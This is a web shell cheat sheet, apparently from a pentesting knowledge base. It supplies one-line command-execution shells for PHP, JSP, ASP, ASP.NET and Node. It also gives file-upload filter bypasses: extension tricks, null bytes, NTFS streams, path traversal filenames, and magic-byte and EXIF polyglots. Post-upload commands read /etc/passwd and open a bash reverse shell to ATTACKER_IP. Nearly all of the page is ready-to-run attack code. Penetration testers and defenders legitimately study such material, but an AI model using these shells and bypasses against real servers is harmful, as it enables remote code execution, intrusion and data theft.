---
title: "Web Shell Cheat Sheet: PHP, ASP.NET and Upload Techniques"
description: >-
  Web shell examples for server-side execution, upload extensions, filename and content-type filters, script runtimes and post-upload usage.
icon: user-secret
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Web Shells

{% hint style="info" %}
**What are Web Shells?**

A web shell is server-side code that exposes an execution interface through HTTP. Uploaded source only executes if the server routes it to an interpreter and the process has the required permissions; a successful upload or readable file is not enough.
{% endhint %}

PHP examples require a PHP execution path. Diagnostic handlers below use fixed commands or static markers; URL, file-extension and web-server routing behavior should be checked separately.

<details open>

<summary>Minimal Single-Language Web Shells</summary>

{% code title="Save as shell.php on an Apache/PHP target; request /shell.php?cmd=id" overflow="wrap" %}
```php
<?php system($_GET['cmd']); ?>
```
{% endcode %}

{% code title="PHP — shell_exec returns output; pair with echo to display" overflow="wrap" %}
```php
<?php echo shell_exec($_REQUEST['c']); ?>
```
{% endcode %}

{% code title="Tomcat/Jetty/JBoss — save as shell.jsp; request /shell.jsp?cmd=whoami" overflow="wrap" %}
```text
<%@ page import="java.util.*,java.io.*" %><% Process p=Runtime.getRuntime().exec(request.getParameter("cmd")); BufferedReader d=new BufferedReader(new InputStreamReader(p.getInputStream())); String l; while((l=d.readLine())!=null){out.println(l);} %>
```
{% endcode %}

{% code title="Save as shell.jspx; .jspx is valid XML so it can dodge naive .jsp filters" overflow="wrap" %}
```text
<jsp:scriptlet>Runtime.getRuntime().exec(request.getParameter("cmd"));</jsp:scriptlet>
```
{% endcode %}

{% code title="IIS classic ASP — save as shell.asp; request /shell.asp?cmd=whoami" overflow="wrap" %}
```text
<% Response.Write(CreateObject("WScript.Shell").Exec("cmd /c " & Request.QueryString("cmd")).StdOut.ReadAll()) %>
```
{% endcode %}

{% code title="IIS ASP.NET — save as shell.aspx; request /shell.aspx?cmd=whoami" overflow="wrap" %}
```text
<%@ Page Language="C#" %><% System.Diagnostics.Process p = new System.Diagnostics.Process(); p.StartInfo.FileName="cmd.exe"; p.StartInfo.Arguments="/c "+Request["cmd"]; p.StartInfo.UseShellExecute=false; p.StartInfo.RedirectStandardOutput=true; p.Start(); Response.Write("<pre>"+p.StandardOutput.ReadToEnd()+"</pre>"); %>
```
{% endcode %}

{% code title="Node — run with: node shell.js, then curl http://host:8888/?cmd=id" overflow="wrap" %}
```text
require('http').createServer((q,r)=>require('child_process').exec(require('url').parse(q.url,true).query.cmd,(e,o)=>r.end(o))).listen(8888)
```
{% endcode %}

</details>

<details open>

<summary>system() One-Liner Shells</summary>

{% code title="Try when other exec functions are disabled in php.ini disable_functions" overflow="wrap" %}
```php
<?php passthru($_GET['cmd']); ?>
```
{% endcode %}

{% code title="PHP — backticks are an alias for shell_exec()" overflow="wrap" %}
```php
<?php echo `$_GET[cmd]`; ?>
```
{% endcode %}

{% code title="Requires short_open_tag enabled (default in modern PHP); /x.php?0=id" overflow="wrap" %}
```text
<?=`$_GET[0]`?>
```
{% endcode %}

{% code title="PHP — wraps output in &lt;pre&gt; for clean browser display" overflow="wrap" %}
```php
<?php if(isset($_GET['cmd'])){echo '<pre>';$c=$_GET['cmd'];system($c);echo '</pre>';} ?>
```
{% endcode %}

{% code title="POST x=system(&#x27;id&#x27;); to it — flexible but executes raw PHP" overflow="wrap" %}
```php
<?php eval($_POST['x']); ?>
```
{% endcode %}

{% code title="JSP — blind exec; use for fire-and-forget like a reverse shell" overflow="wrap" %}
```text
<%= Runtime.getRuntime().exec(request.getParameter("c")) %>
```
{% endcode %}

</details>

<details open>

<summary>Extension &amp; Filename Bypasses</summary>

{% code title="Try when .php is blocked; .phtml and .phar are common winners" overflow="wrap" %}
```text
shell.php5  /  shell.phtml  /  shell.pht  /  shell.phar
```
{% endcode %}

{% code title="Effective against naive lowercase-only string comparisons" overflow="wrap" %}
```text
shell.pHp  /  shell.PHP  /  shell.Php5
```
{% endcode %}

{% code title="Apache mod_mime can execute the .php in shell.php.jpg" overflow="wrap" %}
```text
shell.php.jpg  /  shell.jpg.php
```
{% endcode %}

{% code title="Legacy null-byte truncation; mostly old stacks but still seen in CTFs" overflow="wrap" %}
```text
shell.php%00.jpg  /  shell.php\x00.jpg
```
{% endcode %}

{% code title="IIS/Windows targets — ::$DATA is the NTFS alternate data stream bypass" overflow="wrap" %}
```text
shell.php.....  /  shell.php%20  /  shell.php::$DATA
```
{% endcode %}

{% code title="Test filename values like ../shell.php or ..\\shell.php" overflow="wrap" %}
```text
POST /upload  ...  Content-Disposition: form-data; name="file"; filename="shell.jpg"  ->  rename via path traversal: filename="../shell.php"
```
{% endcode %}

</details>

<details open>

<summary>Content-Type &amp; Magic-Byte Bypasses</summary>

{% code title="Edit the multipart sub-part header in Burp Repeater" overflow="wrap" %}
```http
Content-Type: image/jpeg   (on the multipart part for shell.php)
```
{% endcode %}

{% code title="Works against getimagesize()/finfo checks expecting a real image header" overflow="wrap" %}
```text
GIF89a;\n<?php system($_GET['cmd']); ?>
```
{% endcode %}

{% code title="Use a hex editor or printf to prepend the FFD8FFE0 bytes" overflow="wrap" %}
```text
\xFF\xD8\xFF\xE0 ... <?php system($_GET['cmd']); ?>
```
{% endcode %}

{% code title="Strongest image-shell bypass — survives re-validation and getimagesize()" overflow="wrap" %}
```bash
exiftool -Comment='<?php system($_GET["cmd"]); ?>' real.jpg -o shell.php.jpg
```
{% endcode %}

</details>

<details open>

<summary>Post-Upload Execution &amp; Usage</summary>

{% code title="First request after upload — verify RCE with id/whoami" overflow="wrap" %}
```bash
curl 'http://target/uploads/shell.php?cmd=id'
```
{% endcode %}

{% code title="Stealthier than GET; for shell.php with $_REQUEST[&#x27;c&#x27;] or $_POST[&#x27;c&#x27;]" overflow="wrap" %}
```bash
curl -s 'http://target/shell.php' --data 'c=cat /etc/passwd'
```
{% endcode %}

{% code title="Start listener first: nc -lvnp 4444; upgrades web shell to a TTY" overflow="wrap" %}
```bash
curl 'http://target/shell.php?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/ATTACKER_IP/4444%200%3E%261%27'
```
{% endcode %}

{% code title="Tomcat pathinfo and IIS semicolon (;) parsing quirks" overflow="wrap" %}
```bash
curl 'http://target/shell.jsp.jpg/.jsp?cmd=whoami'   (semicolon/path trick: /shell.jsp;.jpg)
```
{% endcode %}

</details>
